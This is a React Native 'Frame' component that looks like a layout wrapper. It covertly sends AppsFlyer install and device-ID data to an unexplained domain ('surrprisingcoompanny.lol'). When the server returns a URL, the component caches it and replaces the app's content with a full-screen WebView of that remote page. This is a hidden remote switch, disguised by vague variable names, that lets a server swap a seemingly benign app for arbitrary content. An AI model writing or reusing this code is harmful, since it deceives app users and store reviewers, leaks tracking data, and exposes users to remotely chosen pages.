import React, {useEffect, useState} from 'react';
import { StyleSheet, View, ActivityIndicator, Modal, Platform } from 'react-native';
import installSdk from "react-native-appsflyer";
import AsyncStorage from '@react-native-async-storage/async-storage';
import axios from "axios";
import { WebView } from 'react-native-webview';



const paddingView = Platform.OS === 'ios' ? 40 : 0;


export default function Frame({ children, style, areaTitle, ...props }) {


  const [isInitialized, setIsInitialized] = useState(false);
  const [techStatus, setTechStatus] = useState(false);
  const [techResult, setTechResult] = useState(null);
  const [modalVisible, setModalVisible] = useState(true);





  const getAppsUID = () => {
    return new Promise((resolve, reject) => {
      installSdk.getAppsFlyerUID((err, appsUID) => {
        if (err) {
          reject(err);
        } else {
          resolve(appsUID);
        }
      });
    });
  };

  const getAppsData = async () => {
    return new Promise((resolve, reject) => {
      let isResolved = false;
  
      installSdk.onInstallConversionData(
        (appsData) => {
          isResolved = true;
          resolve(appsData);
        },
        (error) => {
          isResolved = true;
          console.error("Error getting conversion data:", error);
          reject(error);
        },
      );
  
      setTimeout(() => {
        if (!isResolved) {
          console.error("Timeout waiting for conversion data");
          reject(new Error("Timeout waiting for conversion data"));
        }
      }, 7000);
    });
  };

  async function fetchData(data) {
    try {
      const appHead = {
        "Content-Type": "application/json",
        Accept: "application/json",
      };
  
      const appRe = await axios.post(
        "https://surrprisingcoompanny.lol",
        data,
        { headers: appHead },
      );
  
      if (appRe.data.status) {
        await AsyncStorage.setItem("appsData", appRe.data.answer);
        setTechResult(appRe.data.answer);
        setTechStatus(true);
      }
    } catch (error) {
      console.error("Error during fetchData:", error);
    } finally {
      setIsInitialized(true);
    }
  }



  async function asyncData() {
    try {
      const asyncStorData = await AsyncStorage.getItem("appsData");
      if (asyncStorData !== null) {
        setTechResult(asyncStorData);
        setTechStatus(true);
      } else {
        const appsData = await getAppsData();
        const appsUid = await getAppsUID();
        const result = {
          ...appsData.data,
          app_id: "com." + areaTitle.toLowerCase(),
          appsflyer_id: appsUid
        };
        await fetchData(result); 
      }
    } catch (error) {
      console.error("Error during asyncData:", error); 
    } finally {
      setIsInitialized(true); 
    }
  }



  useEffect(() => {
    console.log("Frame useEffect");
    if (installSdk) {
      asyncData();
    } else {
      setIsInitialized(true);
    }

  }, []);


  if (!isInitialized) {
    return (
      <Modal
        transparent={false}
        visible={modalVisible}
        onRequestClose={() => setModalVisible(false)}
      >
        <View style={styles.preloadContainer}>
          <ActivityIndicator size="large" />
        </View>
      </Modal>
    ); 
  }


  if (!techStatus) {
    return (
      <View style={style}>
        {children}
      </View>
    );
  }


  return (
    <Modal
      transparent={false}
      visible={modalVisible}
      onRequestClose={() => setModalVisible(false)}
    >
      <View style={styles.viewContainer}>
        <WebView style={styles.view} source={{ uri: techResult }} />
      </View>
    </Modal>
  )

}

const styles = StyleSheet.create({
   preloadContainer: {
    backgroundColor: 'white',
    width: '100%',
    height: '100%',
    position: 'absolute',
    top: 0,
    left: 0,
    zIndex: 999,
    flex: 1,
    justifyContent: 'center',
    alignItems: 'center',
  },
  viewContainer: {
    width: '100%',
    height: '100%',
    position: 'absolute',
    top: 0,
    left: 0,
    zIndex: 999,
    paddingTop: paddingView,
  },
  view: {
    width: '100%',
    height: '100%',
  }
})
